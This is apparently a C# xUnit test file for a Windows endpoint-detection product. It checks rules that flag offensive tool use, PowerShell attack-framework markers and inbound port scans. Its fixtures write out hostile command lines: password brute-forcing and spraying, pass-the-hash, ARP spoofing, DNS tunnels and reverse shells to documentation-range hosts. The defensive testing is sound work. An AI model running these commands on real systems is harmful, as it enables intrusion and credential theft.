using System;
using System.Collections.Generic;
using System.Linq;
using Gnyida.Core;
using Xunit;
namespace Gnyida.Tests
{
    /// <summary>
    /// Defenses against the Kali Linux tool families used against or from a Windows PC: the data-driven toolkit
    /// rule, the PowerShell framework markers and the inbound port-scan tracker. Each rule is covered by positive
    /// findings, benign lookalikes and a tier assertion.
    /// </summary>
    public class AttackToolkitTests
    {
        private const string NtHash = "aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0";
        private static DetectionEvent? Run(string image, string cmd, bool scriptText = false)
        {
            var pt = new ProcessTelemetry
            {
                ProcessName = System.IO.Path.GetFileNameWithoutExtension(image), ProcessId = 6150, ImagePath = image,
                CommandLine = cmd, ParentProcessName = "cmd", ParentProcessId = 1000, IsScriptBlockText = scriptText
            };
            return new OffensiveToolkitRule().Evaluate(new FusedTelemetryContext { TriggeringEvent = pt, ProcessId = pt.ProcessId });
        }
        [Fact]
        public void EntryTable_LoadsAndIsLarge() => Assert.True(OffensiveToolkitRule.EntryCount > 100);
        // ---- Tier1: tool name plus attack shape ----
        [Theory]
        [InlineData(@"C:\t\medusa.exe", "medusa -h 10.0.0.5 -u admin -P pw.txt -M ssh", TerminalFamily.CredentialDump)]
        [InlineData(@"C:\t\ncrack.exe", "ncrack -u root -P pw.txt ssh://10.0.0.5", TerminalFamily.CredentialDump)]
        [InlineData(@"C:\Python\python.exe", "python patator.py ssh_login host=10.0.0.5 user=root password=FILE0 0=pw.txt", TerminalFamily.CredentialDump)]
        [InlineData(@"C:\t\nxc.exe", "nxc smb 10.0.0.0/24 -u admin -p Passw0rd", TerminalFamily.CredentialDump)]
        [InlineData(@"C:\t\netexec.exe", "netexec smb 10.0.0.5 -u admin -H " + NtHash, TerminalFamily.CredentialDump)]
        [InlineData(@"C:\t\kerbrute.exe", "kerbrute passwordspray -d corp.local users.txt Summer2024", TerminalFamily.CredentialDump)]
        [InlineData(@"C:\t\thc-pptp-bruter.exe", "thc-pptp-bruter -u admin -w words.txt 10.0.0.5", TerminalFamily.CredentialDump)]
        [InlineData(@"C:\t\iodine.exe", "iodine -f -P secret t.example.com", TerminalFamily.C2Beacon)]
        [InlineData(@"C:\t\dns2tcpc.exe", "dns2tcpc -z tunnel.example.com -r ssh -l 2222 203.0.113.1", TerminalFamily.C2Beacon)]
        [InlineData(@"C:\t\ptunnel.exe", "ptunnel -p 203.0.113.1 -lp 8000 -da 198.51.100.7 -dp 22", TerminalFamily.C2Beacon)]
        [InlineData(@"C:\t\proxytunnel.exe", "proxytunnel -p proxy:8080 -d target.example.com:22", TerminalFamily.C2Beacon)]
        [InlineData(@"C:\Python\python.exe", "python responder.py -I eth0 -wrf", TerminalFamily.CredentialDump)]
        [InlineData(@"C:\Windows\System32\wsl.exe", "wsl -e responder -I eth0", TerminalFamily.CredentialDump)]
        [InlineData(@"C:\t\bettercap.exe", "bettercap -iface eth0 -eval \"net.probe on; arp.spoof on\"", TerminalFamily.CredentialDump)]
        [InlineData(@"C:\t\ettercap.exe", "ettercap -T -q -M arp:remote /10.0.0.1// /10.0.0.5//", TerminalFamily.CredentialDump)]
        [InlineData(@"C:\t\pth-winexe.exe", "pth-winexe -U corp/admin%" + NtHash + " //10.0.0.5 cmd", TerminalFamily.CredentialDump)]
        [InlineData(@"C:\t\xfreerdp.exe", "xfreerdp /v:10.0.0.5 /u:admin /pth:31d6cfe0d16ae931b73c59d7e0c089c0", TerminalFamily.CredentialDump)]
        [InlineData(@"C:\t\sbd.exe", "sbd -l -p 4444 -e cmd.exe", TerminalFamily.ReverseShell)]
        public void ToolWithAttackShape_IsTier1Kill(string image, string cmd, TerminalFamily family)
        {
            var d = Run(image, cmd);
            Assert.NotNull(d);
            Assert.Equal(DetectionTier.Tier1Behavioral, d!.Tier);
            Assert.Equal(ResponseAction.KillProcessTree, d.AuthorizedResponse);
            Assert.Equal(family, d.Family);
            Assert.Contains("MITRE", d.Evidence);
        }
        [Fact]
        public void Evidence_NeverContainsHashesOrPasswords()
        {
            var d = Run(@"C:\t\pth-winexe.exe", "pth-winexe -U corp/admin%" + NtHash + " //10.0.0.5 cmd");
            Assert.NotNull(d);
            var all = d!.Evidence + d.Reasoning + string.Join("|", d.Metadata.Values);
            Assert.DoesNotContain("31d6cfe0d16ae931b73c59d7e0c089c0", all);
            Assert.DoesNotContain("aad3b435b51404eeaad3b435b51404ee", all);
        }
        // ---- Tier2: honest-use tools and name-only matches ----
        [Theory]
        [InlineData(@"C:\t\hashcat.exe", "hashcat -m 1000 -a 0 hashes.txt rockyou.txt")]
        [InlineData(@"C:\t\nmap.exe", "nmap -sS -p- 10.0.0.0/24")]
        [InlineData(@"C:\t\masscan.exe", "masscan 10.0.0.0/8 -p80")]
        [InlineData(@"C:\t\weevely.exe", "weevely generate pass agent.php")]
        [InlineData(@"C:\t\samdump2.exe", "samdump2 system sam")]
        [InlineData(@"C:\t\plink.exe", "plink -D 1080 user@host")]
        [InlineData(@"C:\t\mitmproxy.exe", "mitmproxy --listen-port 8080")]
        [InlineData(@"C:\t\unknown.exe", "unknown.exe -hashes " + NtHash)]
        public void HonestUseOrNameOnly_IsTier2LogOnly(string image, string cmd)
        {
            var d = Run(image, cmd);
            Assert.NotNull(d);
            Assert.Equal(DetectionTier.Tier2Indicator, d!.Tier);
            Assert.Equal(ResponseAction.LogOnly, d.AuthorizedResponse);
            Assert.Null(d.Family);
            Assert.Equal(SignalType.Generic, d.SignalType);
        }
        // ---- Benign lookalikes ----
        [Theory]
        [InlineData(@"C:\Program Files\Medusa\medusa.exe", "medusa.exe --open C:\\docs\\a.txt")]
        [InlineData(@"C:\Windows\System32\notepad.exe", "notepad C:\\iodine\\readme.txt")]
        [InlineData(@"C:\Windows\explorer.exe", "explorer C:\\tools\\hashcat")]
        [InlineData(@"C:\t\hashcat.exe", "hashcat --version")]
        [InlineData(@"C:\t\nmap.exe", "nmap --version")]
        [InlineData(@"C:\t\john.exe", "john --help")]
        [InlineData(@"C:\t\ettercap.exe", "ettercap --help")]
        [InlineData(@"C:\t\responder.exe", "responder.exe")]
        [InlineData(@"C:\t\iodine.exe", "iodine --help")]
        [InlineData(@"C:\t\plink.exe", "plink user@host")]
        [InlineData(@"C:\Windows\System32\OpenSSH\ssh.exe", "ssh -L 8080:localhost:80 host")]
        [InlineData(@"C:\Windows\System32\curl.exe", "curl https://example.com/hashcat")]
        [InlineData(@"C:\Program Files\Git\bin\git.exe", "git commit -m \"responder -I notes\"")]
        [InlineData(@"C:\Windows\System32\cmd.exe", "cmd /c echo radiodine")]
        [InlineData(@"C:\t\nxc.exe", "nxc --version")]
        public void BenignLookalikes_AreNotReported(string image, string cmd) => Assert.Null(Run(image, cmd));
        [Fact]
        public void ScriptBlockText_IsIgnored()
            => Assert.Null(Run(@"C:\Windows\System32\powershell.exe", "iodine -f -P secret t.example.com", scriptText: true));
        [Fact]
        public void StemMatching_IsExactNotSubstring()
        {
            Assert.Equal("iodine", OffensiveToolkitRule.StemOf(@"C:\tools\Iodine.EXE"));
            Assert.Equal("responder", OffensiveToolkitRule.StemOf("/opt/Responder.py"));
            Assert.Null(Run(@"C:\t\radiodine.exe", "radiodine -f -P x t.example.com"));
        }
        [Fact]
        public void HugeCommandLine_IsBoundedAndDoesNotThrow()
        {
            var d = Run(@"C:\t\iodine.exe", "iodine -f -P secret t.example.com " + new string('a', 300_000));
            Assert.NotNull(d);
        }
        // ---- PowerShell frameworks ----
        [Theory]
        [InlineData("IEX (Invoke-Shellcode -Shellcode $sc)")]
        [InlineData("Invoke-ReflectivePEInjection -PEBytes $b -ProcId 4")]
        [InlineData("Get-GPPPassword -Server dc01")]
        [InlineData("Invoke-Kerberoast -OutputFormat Hashcat")]
        [InlineData("Invoke-PowerShellTcp -Reverse -IPAddress 203.0.113.1 -Port 4444")]
        [InlineData("powercat -c 203.0.113.1 -p 4444 -e cmd")]
        [InlineData("invoke-shellcode -payload windows/meterpreter")]
        public void FrameworkCriticalFunctions_AreMatchedAndCritical(string script)
        {
            var matched = ScriptExecutionMonitor.MatchMaliciousPatterns(script);
            Assert.NotEmpty(matched);
            Assert.True(ScriptExecutionMonitor.IsCriticalScriptMatch(matched));
        }
        [Theory]
        [InlineData("Get-Keystrokes -LogPath C:\\k.txt")]
        [InlineData("Invoke-Portscan -Hosts 10.0.0.0/24")]
        [InlineData("Out-EncryptedScript .\\a.ps1 pw salt")]
        public void FrameworkNonCriticalFunctions_AreMatchedButNotCritical(string script)
        {
            var matched = ScriptExecutionMonitor.MatchMaliciousPatterns(script);
            Assert.NotEmpty(matched);
            Assert.False(ScriptExecutionMonitor.IsCriticalScriptMatch(matched));
        }
        [Theory]
        [InlineData("Get-Process | Sort-Object CPU")]
        [InlineData("Get-ChildItem C:\\Users -Recurse")]
        [InlineData("Write-Host 'power and cat'")]
        public void OrdinaryScripts_AreNotMatched(string script)
            => Assert.Empty(ScriptExecutionMonitor.MatchMaliciousPatterns(script));
        // ---- Inbound port scans ----
        private static readonly DateTime T0 = new(2026, 1, 1, 12, 0, 0, DateTimeKind.Utc);
        [Fact]
        public void ManyDistinctPortsFromOneSource_IsReportedOnce()
        {
            var t = new PortScanTracker();
            var hits = new List<PortScanVerdict>();
            for (int i = 0; i < 60; i++)
            {
                var v = t.Observe("203.0.113.40", 1000 + i, T0.AddMilliseconds(i * 100));
                if (v != null) hits.Add(v);
            }
            Assert.Single(hits);
            Assert.Equal("203.0.113.40", hits[0].Source);
            Assert.True(hits[0].DistinctPorts >= 15);
            Assert.Equal(1000, hits[0].LowPort);
        }
        [Fact]
        public void OnePortRetriedManyTimes_IsNotAScan()
        {
            var t = new PortScanTracker();
            for (int i = 0; i < 500; i++) Assert.Null(t.Observe("198.51.100.9", 3389, T0.AddMilliseconds(i * 50)));
        }
        [Fact]
        public void SlowProbing_StaysOutsideTheWindow()
        {
            var t = new PortScanTracker();
            for (int i = 0; i < 40; i++) Assert.Null(t.Observe("203.0.113.41", 2000 + i, T0.AddSeconds(i * 20)));
        }
        [Theory]
        [InlineData("127.0.0.1")]
        [InlineData("::1")]
        [InlineData("0.0.0.0")]
        [InlineData("255.255.255.255")]
        [InlineData("224.0.0.251")]
        [InlineData("ff02::fb")]
        [InlineData("169.254.10.5")]
        [InlineData("not-an-ip")]
        [InlineData("")]
        public void UnusableSources_AreIgnored(string source)
        {
            var t = new PortScanTracker();
            for (int i = 0; i < 100; i++) Assert.Null(t.Observe(source, 1000 + i, T0.AddMilliseconds(i)));
            Assert.Equal(0, t.TrackedSources);
        }
        [Fact]
        public void PrivateLanSource_IsStillReported()
        {
            var t = new PortScanTracker();
            PortScanVerdict? v = null;
            for (int i = 0; i < 30; i++) v ??= t.Observe("192.168.1.77", 100 + i, T0.AddMilliseconds(i));
            Assert.NotNull(v);
        }
        [Fact]
        public void MappedIpv4_IsUnwrapped() => Assert.Equal("203.0.113.5", PortScanTracker.NormalizeSource("::ffff:203.0.113.5"));
        [Fact]
        public void InvalidPorts_AreIgnored()
        {
            var t = new PortScanTracker();
            Assert.Null(t.Observe("203.0.113.5", 0, T0));
            Assert.Null(t.Observe("203.0.113.5", 70000, T0));
            Assert.Equal(0, t.TrackedSources);
        }
        [Fact]
        public void SourceTable_IsBounded()
        {
            var t = new PortScanTracker();
            for (int i = 0; i < PortScanTracker.MaxSources + 400; i++)
                t.Observe($"10.{(i >> 16) & 255}.{(i >> 8) & 255}.{i & 255}", 80, T0.AddMilliseconds(i));
            Assert.True(t.TrackedSources <= PortScanTracker.MaxSources);
        }
    }
}
